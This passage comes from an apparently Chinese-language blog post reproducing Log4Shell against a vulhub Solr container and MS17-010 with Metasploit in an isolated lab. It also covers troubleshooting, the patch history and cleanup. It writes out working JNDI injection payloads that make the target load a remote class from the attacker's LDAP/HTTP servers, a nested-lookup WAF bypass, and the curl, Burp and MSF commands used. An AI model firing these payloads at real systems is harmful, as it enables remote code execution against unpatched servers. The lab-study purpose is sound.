**一条请求，一条回答，DN 完整。** `Unsupported operation:` 后面那串是被求值之后剩下的东西——`${jndi:` 和结尾的 `}` 已经没了，中间 `ldap://...` 原样留着。说明 log4j 解析了，Solr 只是不认识这个"操作"。

400 不是失败。log4j 是在写日志的时候求值的，那时候业务逻辑还没开始处理请求。

#### 6.2 抓包：确认发出去的到底是什么

浏览器发出去的东西看不见，中间任何一层都可能改字符，抓一次包最省事。

Burp 开着，代理监听 `127.0.0.1:8080`。让 Edge 走这个代理，另起一个干净的实例（不污染日常那个窗口）：

```bash
"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --proxy-server=127.0.0.1:8080 --user-data-dir=C:\Users\ZhuanZ\AppData\Local\Temp\l4j\edgeprof "http://192.168.246.128:8983/solr/admin/cores?action=${jndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com}"
```

> 在 Git Bash 里这行要用单引号把 URL 包起来，否则 `${...}` 先被 bash 吃掉（第 7 节第三条）。

Burp 里点 `代理 → HTTP 历史记录`，第三条就是它：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/05-burp-history.png" alt="Burp 里抓到的那条请求" style="width:50%;">

请求行原样是：

```http
GET /solr/admin/cores?action=${jndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com} HTTP/1.1
Host: 192.168.246.128:8983
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Edg/158.0.0.0
```

`${`、`}`、两个逗号，全在。响应 `HTTP/1.1 400 Bad Request`，body 和浏览器里看到的一样。这条记录还能右键"发送到重放器"，改一个字符再发，比反复改地址栏快得多——下一小节就是用它调 payload。

#### 6.3 重放器：改一个字符再发

调 payload 的时候别反复动地址栏。Burp 里那条记录右键 → `发送到重放器`（快捷键 Ctrl+R），会开一个 `重放器` 标签页：左边是原始请求，右边是响应，点左上角 `发送` 就再发一次。同一个请求想发几次发几次，标签页还都留着，前后对比很方便。

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/07-burp-repeater.png" alt="重放器里的嵌套写法" style="width:50%;">

这一发我把 payload 换成了嵌套写法：

```http
GET /solr/admin/cores?action=${${lower:j}ndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com} HTTP/1.1
```

`${lower:j}` 会先被求值成 `j`，和后面的 `ndi` 拼起来还是 `jndi`，整串跟原 payload 等价。这么写只有一个用处：**绕过按字面量匹配 `${jndi:` 的 WAF**。靶场里没有 WAF，我这么写是为了看 log4j 认不认嵌套——认，链照样通。

响应还是 400，`msg` 这次把整串原样回显了：

```json
"msg": "Unsupported operation: ${${lower:j}ndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com}"
```

**别拿这个 `msg` 当判据。** 它只是 Solr 把 `action` 当操作名报错时的回显，有时候是求值后的结果、有时候是原样，取决于它拼这条错误信息时走的是哪条替换路径。真正的判据在 Windows 这边两个窗口的日志里：

```text
[LDAP 21:58:12.354] CONNECT conn=22 from="192.168.246.128:60572" to="192.168.246.1:1389"
[LDAP 21:58:12.356] SEARCH REQUEST conn=22 op=1 msgID=2
    base="cn=Probe,dc=example,dc=com" scope=0 filter="(objectClass=*)" attrs="ALL"
[LDAP 21:58:12.356] SEARCH RESULT conn=22 op=1 msgID=2 resultCode=0 etime=0.215 entriesReturned=1
```

这一发进来 **8 个连接**（conn=22 到 conn=29），每个都是 `resultCode=0 entriesReturned=1`；HTTP 窗口跟着 8 条 `GET /Probe.class 200`；靶机上的标记文件：

```text
loaded-by-jndi 1796392692750
```

同一个 payload 用普通写法（`${jndi:...}`）发，LDAP 只有 2 个连接、2 次下载（6.5 那组 `conn=4` 的日志）。嵌套写法是 8 次，多出来的 6 次来自 Solr 在这一条请求上打了多条日志、每条各求值一次——次数变了，结论没变。**只要 LDAP 有连接、HTTP 有下载，链就是通的。**

再试一个：把逗号写成 `%2C`。

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/08-burp-repeater-pct.png" alt="重放器里的 %2C 写法" style="width:50%;">

```http
GET /solr/admin/cores?action=${jndi:ldap://192.168.246.1:1389/cn=Probe%2Cdc=example%2Cdc=com} HTTP/1.1
```

响应 `msg` 里逗号又变回来了：

```json
"msg": "Unsupported operation: ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com"
```

`%2C` 是合法的 URL 转义，Solr 解参数时还原成逗号，log4j 拿到的还是带逗号的 DN。LDAP 那边 `conn=30`、`conn=31` 两个连接，`GET /Probe.class` 两条，标记文件 `loaded-by-jndi 1796392755392`。这条路在绕 curl 的时候用得上（下一小节）。

最后做个对照，确认这套判断方法本身没毛病。发 `${foo:bar}`：

```text
Unsupported operation: bar
```

发 `${lower:ABC}`：

```text
Unsupported operation: ABC
```

两个都是 400，`msg` 都是求值之后的结果，但 LDAP 窗口一条连接都没有——`foo`、`lower` 不是 JNDI，求值完就结束了，不会往外连。**所以：400 加 msg 变了，只说明"表达式被求值了"；LDAP 有连接，才说明"求值走到了 JNDI"。** 这两步分开看，卡住的时候才知道停在哪一段。

#### 6.4 换成 curl，为什么回来三块 400

上面是手搓的顺序。我第一次其实是反过来的——先拿 curl 打，屏幕上回来三块 400，卡了半天；后来在浏览器里原样一贴，一条就通了，才回头去查 curl。

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/14-l4j-curl-three.png" alt="curl 一条命令，回来三块 400" style="width:50%;">

一个请求，三个回答。**不是 Solr 拆的，是 curl 拆的。**

curl 默认开着 URL globbing：URL 里出现 `{...}`，它当成"花括号展开"，把里面按逗号切开，一个 URL 变成多个，挨个发。我 payload 里的 `{jndi:...cn=Probe,dc=example,dc=com}` 正好被它当成了三个备选，`{` 和 `}` 还被一起吃掉——所以第一段开头剩一个孤零零的 `$`。三段各自发出去，各自 400，就是屏幕上那三块。

上面第二组命令用 `-w '%{url_effective}'` 把 curl 真正请求的地址打了出来，三条跟三块 400 一一对应，账就对上了。

再补一个反证：`action` 根本不按逗号拆。直接发 `action=aaa,bbb,ccc`，回来的是一条 400、整串都在（`Unsupported operation: aaa,bbb,ccc`）。`action` 是个枚举，只认 `STATUS`、`RELOAD` 这类值，其余一律报这个错。没有"逗号分隔多个操作"这回事——这一点我一开始想错了，写在这儿免得你也绕进去。

**两种改法，选一个**：加 `-g`（`--globoff`）关掉 globbing；或者把逗号写成 `%2C`，URL 里没有逗号，curl 没得拆。两个都是 `HTTP 400`、都只发一条，`msg` 里是完整 DN。

**所以"浏览器能打、curl 打不了"是错的**——同一条链，curl 只是多了一层自己的 URL 处理。手搓和抓包看到的才是线上真实发出去的东西；curl 出问题先怀疑 curl 的参数，别怀疑靶机。

#### 6.5 四段证据对上，链才算闭合

还是 400，但靶机那边已经开始动了。LDAP 窗口里靶机连进来，查那条记录，拿走引用：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/18-l4j-ldap-hit.png" alt="LDAP 收到靶机的查询" style="width:50%;">

`resultCode=0`、`entriesReturned=1`——查询成功，引用被取走了。

紧接着 HTTP 窗口收到两次下载：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/17-l4j-http.png" alt="HTTP 服务收到两次 Probe.class 请求" style="width:50%;">

注意来源地址是 `192.168.246.128`，不是容器的 `172.20.0.2`——容器出网要经过 Kali 的 NAT，所以到了 Windows 这边看到的是 Kali 的地址。想看容器本身的地址，得在 Kali 上抓或者看 `docker logs`。下载了两次是正常的：JNDI 会先取一次校验，再取一次加载。

最后在 Kali 上进容器，看标记文件，顺便看它是以谁的身份跑的：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/04-jndi-marker.png" alt="靶机上的标记文件与身份" style="width:50%;">

四段齐了。每段单独都能说明问题：

| 观察点 | 看到什么 | 说明什么 |
| --- | --- | --- |
| 靶机响应 | `Unsupported operation: ...` | log4j 把 `${jndi:...}` 当表达式求值了 |
| LDAP | `SEARCH RESULT resultCode=0` | 靶机主动连出来，引用被取走 |
| HTTP | `GET /Probe.class 200` | 靶机从我的机器下载了远程类 |
| 靶机文件 | `loaded-by-jndi ...` | 静态块执行了，任意代码执行成立 |

需要说清楚的是：`Probe` 的静态块只是写了个时间戳，**它证明的是"任意 Java 代码在靶机上被执行了"，不是"命令执行"**。真实利用会把这个位置换成 `Runtime.getRuntime().exec(...)`，那就是拿 shell。复现阶段用探针更清楚——你能把"类加载了"和"命令跑了"分开验证，出问题也好定位。容器里是 root 跑的，所以 `id` 直接是 `uid=0`。

### 7. 这一节里容易卡住的几个点

**第一，回来三块 400，是 curl 拆的，不是 Solr。** 6.4 那节说了，加 `-g` 或者把逗号写成 `%2C` 都行。反过来，`action=aaa,bbb,ccc` 回来的是**一条** 400、整串都在，说明 Solr 没按逗号拆 `action`——别把锅扣给它。

**第二，JDK 版本太高，远程类加载被拒。**

从 **JDK 8u191 / 6u201 / 7u201 / 11.0.1** 开始，`com.sun.jndi.ldap.object.trustURLCodebase` 默认是 `false`。表现是 LDAP 有 `CONNECT` 和 `SEARCH`，但 HTTP 一个请求都没有，目标端日志里会出现 `Reference Class Name: Probe`——引用取回来了，卡在"按 codebase 下载"这一步。这条我在本地最小程序上专门做了一组对照：同一段 payload，加 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true` 时 HTTP 会收到 `GET /Probe.class 200`、标记文件生成；去掉这个参数，HTTP 一条请求都没有，目标端日志里只剩一行 `Reference Class Name: Probe`。同一份 payload、同一个 LDAP 服务，只差这一个开关，结果完全两样——这就是"能替换、不下载"最干净的样本。

两条应对：用 vulhub 的镜像（JDK 8u102，开箱即用）；或者自己做实验时加 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`。后者只是本地模拟老版本行为，**不代表真实环境能这么打**——真实环境这个开关是关的，高版本 JDK 上要换成本地 gadget 链（JNDIExploit 的 `/Basic/Command/...` 那条路）。

**能替换、不下载 = 版本问题，不是网络问题。** 这个判据很有用，能省掉大量查防火墙的时间。

**第三，payload 被 shell 吃掉。**

`${}` 在 bash 里会被当变量展开。必须用单引号：

```bash
# 错误：双引号，${jndi:...} 变成空字符串
curl "http://target/solr/admin/cores?action=${jndi:ldap://...}"

# 正确：单引号
curl 'http://target/solr/admin/cores?action=${jndi:ldap://...}'
```

判据：LDAP 窗口没有 `CONNECT`，先回头看一眼发出去的 URL 里 `${` 还在不在。

**第四，类编译出来版本太高，或者标记文件路径拼错。**

前者报 `UnsupportedClassVersionError`，用 `javac --release 8`；后者文件落在 `/tmpjndi-probe.txt` 而不是 `/tmp/jndi-probe.txt`，用 `File.separator`。这两个坑都不会在日志里喊出来，只会让你以为"没打中"。

**还有一个容易把自己骗过去的地方**：`Probe.class` 只能放在 HTTP 服务那个目录里，不要留在任何 classpath 上。如果本地 classpath 里也有 `Probe.class`，JVM 会优先用本地那份，标记文件照样生成，但远程下载根本没发生。验证方法看加载器名字：本地是 `app`，远程是 `FactoryURLClassLoader`。

### 8. 补丁是怎么修的

Log4Shell 的修复分了好几个版本，这个过程本身就很有意思：

- **2.15.0**：JNDI lookup 默认关闭（`log4j2.enableJndiLookup=false`），LDAP 只允许连 localhost，远程协议只留 `java:`，反序列化类做了白名单
- **2.16.0**：**移除 message lookup**——消息体里的 `${}` 不再被求值，JNDI 默认关闭且不再支持通过配置重新打开
- **2.17.0**：修了 DoS（CVE-2021-45105）
- **2.17.1**：修了 CVE-2021-44832（JDBC Appender 场景）

2.15.0 的补丁没撑住。它只是限制了 LDAP 的目标地址和协议，但存在绕过：CVE-2021-45046 就是针对 2.15.0 的补丁绕过的，在特定配置下依然能 RCE。所以 2.16.0 换了思路——**不再去修 JNDI，而是把"消息里的 `${}` 会被求值"这件事本身关掉**。

这个修复思路值得记住：当你在一个入口上反复打补丁、每次都被绕过时，说明问题不在入口的过滤规则，而在这个入口本来就不该开。删功能比补规则更安全。

> 另外提一句：`${lower:j}${lower:n}${lower:d}${lower:i}:...` 这种写法是用来绕过 **WAF 的字符串匹配**的，跟 2.15.0 的补丁没关系。WAF 拦 `${jndi:` 这个字面量，你把字母拆开拼一次就绕过了。这也是为什么"靠 WAF 挡 Log4Shell"这个思路从一开始就不靠谱。

---

## 三、两个漏洞对比着看

一个是内核溢出，一个是应用层解析，但利用链的结构其实很像：

| 阶段 | MS17-010 | Log4Shell |
| --- | --- | --- |
| 入口 | 445 端口的 SMB 包 | 任何进日志的用户输入 |
| 触发点 | 内核池长度计算错误 | log4j 的 `${}` 解析 |
| 中间步骤 | 池布局 + 覆盖函数指针 | JNDI 查找 + 远程类加载 |
| 执行 | ROP → shellcode | 类静态代码块 |
| 验证 | meterpreter 回连 | DNSLog / LDAP 日志 / 文件生成 |

共同点：**都是"信任了不该信任的输入"**。MS17-010 信任了客户端给的长度，Log4Shell 信任了用户输入里的表达式。

还有一个共同点更实用：**两者都有"不用自己写利用"的现成路径**。MS17-010 有 MSF 模块；Log4Shell 有 vulhub 靶场，官方 README 现在推荐用 Java Chains，一个 Web 界面填命令就吐出完整的 JNDI URL。我这次没用现成工具，是自己写了个 LDAP 服务——不是因为它更好，是因为我想看清"返回引用"这一步到底长什么样，出问题时能自己判断卡在哪。**第一次复现建议先用现成工具跑通，再用自己写的版本理解原理**，顺序反了容易在细节上耗掉一整天。

---

## 四、复现这两个漏洞，真正会耗时间的地方

时间分布很偏，两头都不是"打"这个动作本身：

**MS17-010 的大头在装系统。** Win7 SP1 x64 装完要打驱动、确认 SMBv1、关防火墙、拍快照，这一套是固定成本，比打漏洞本身慢得多。但这台机器之后所有系统类漏洞都能复用，只花一次。

**Log4Shell 的大头在排查，不在操作。** 命令本身只有几行，但"LDAP 有连接、HTTP 没请求"这种中间状态，需要把利用链拆开一段一段验证，才能定位到是 JDK 版本的问题。我这次真正花时间的不是敲命令，是两件小事：`Probe.class` 编成了 Java 25 的字节码，靶机加载不了；标记文件写到了 `/tmpjndi-probe.txt`，我一直在看 `/tmp/jndi-probe.txt`。两个都不报错，都长得像"没打中"。这也是为什么第 5 节要把探针类写得那么笨——路径用 `File.separator` 拼，编译用 `--release 8`，把这类噪声先掐掉。

**两个漏洞的共同点是：卡住的时候几乎没有报错。** MS17-010 打不中就是没回连，Log4Shell 打不中就是日志里什么都没发生。所以判断"卡在哪一步"的能力，比记住命令重要得多。

---

## 五、复现节奏上的几条建议

如果你也在按清单打，这几条比命令本身有用：

1. **先 check 再打。** MSF 有 `check`，nmap 有 `smb-vuln-ms17-010`，Log4Shell 有 `${java:version}` 和 DNSLog。先确认"能打中"，再研究"怎么打穿"。这样卡住的时候，至少知道不是环境问题。

2. **每一步都留证据，而且留的是文本。** 终端输出直接重定向到文件，比截图好检索。截图只在你需要给别人看的时候补。

3. **打完立刻还原。** Docker 用 `down -v`，VM 用快照。下次重来的时候是干净的，不会因为上次的残留影响判断。

4. **补丁 diff 一定要看。** 这两个漏洞的补丁都很小，改的地方很集中。看懂补丁，比看十篇分析文章都有用——因为它告诉你"作者认为哪里错了"。

5. **不要跳过基础。** 打 Log4Shell 之前先把 JNDI 和 LDAP 的基本概念过一遍，不然看到 `trustURLCodebase` 这个词完全不知道在说什么。PortSwigger 的 JNDI 实验可以做一遍。

---

## 附一：自己跑一遍时该记下什么

我自己的习惯是：每跑一遍，就把原始输出留一份，别只截个图。截图会漏，文本能 grep，过几天回头查"当时到底回了什么"的时候差别很大。下面按漏洞列了该存的东西，基本都是文本，直接重定向就行：

**MS17-010**

```bash
# 检测阶段
nmap -p 445 --script smb-vuln-ms17-010 192.168.246.130 > ms17-check.txt

# MSF 全程（msfconsole 里开日志）
msf6 > spool /tmp/ms17-run.txt
msf6 > run
msf6 > spool off
```

要留的四段：nmap 的 `VULNERABLE` 判定、MSF 从 `Starting non-paged pool grooming` 到 `Triggering free of corrupted buffer` 的完整日志、`getuid` 的输出、打完补丁后再 `check` 的对照结果。

**Log4Shell**

这次是 Windows 打 Kali 的容器，所以证据分在三处，各留一份：

```bash
# ① Windows 上：发出去的请求和靶机返回
curl -s -g 'http://192.168.246.128:8983/solr/admin/cores?action=${jndi:ldap://192.168.246.1:1389/cn=Probe%2Cdc=example%2Cdc=com}' \
  -o /dev/null -w 'HTTP %{http_code}\n' > payload.log 2>&1

# ② Windows 上：两个服务的日志（各开一个窗口，输出重定向到文件）
cd /c/l4j/web && python -m http.server 8000 > http_win.log 2>&1
cd /c/l4j/run && MSYS_NO_PATHCONV=1 java -cp "C:\l4j\run;C:\l4j\unboundid-ldapsdk-4.0.9.jar" LdapRef 1389 http://192.168.246.1:8000/ Probe > ldap_win.log 2>&1

# ③ Kali 上：靶机容器里的标记文件和身份
docker exec cve-2021-44228-solr-1 cat /tmp/jndi-probe.txt > ~/marker.log
docker exec cve-2021-44228-solr-1 id >> ~/marker.log
```

> 攻击端的两个服务在 Windows 本地窗口里跑，窗口关掉服务就没了，所以别关。如果你是通过 SSH 在 Kali 上跑这两个服务，那才需要 `setsid nohup ... </dev/null &`——普通的 `&` 起的进程挂在 SSH 会话上，一断线服务跟着死，你会看到"LDAP 没日志"，其实是它根本没在跑。这个坑我踩过一次，白白怀疑了半天网络。

要留的四段：靶机返回里那句 `Unsupported operation: ...`（证明 log4j 解析了表达式）、LDAP 的 `SEARCH RESULT resultCode=0`、HTTP 的 `GET /Probe.class 200`、靶机上标记文件的内容和 `id` 的输出。本文第二节第 6 小节贴的就是这四段，可以当模板。

另外，本地那遍"最小程序"的完整输出（含一组去掉 `-D` 参数的对照）存在 `raw/log4shell-local-run.txt` 里，那条路用来单独验证 JDK 版本的影响，比在容器里试方便。

**发布前检查**

- 靶机 IP、DNSLog 域名、主机名该打码打码
- 真实哈希值不要贴，靶机的也一样
- 命令里如果用了自己的绝对路径，换成相对路径或占位符

---

## 附二：环境清理

```bash
# Docker 靶场
cd vulhub/log4j/CVE-2021-44228
docker compose down -v

# 确认容器没了
docker ps -a | grep log4j

# VM 靶机
# VMware 里直接还原到"干净基线"快照
```

---

> 所有操作均在本地隔离靶场完成。真实环境中未经授权的渗透测试是违法行为，不在本文讨论范围。
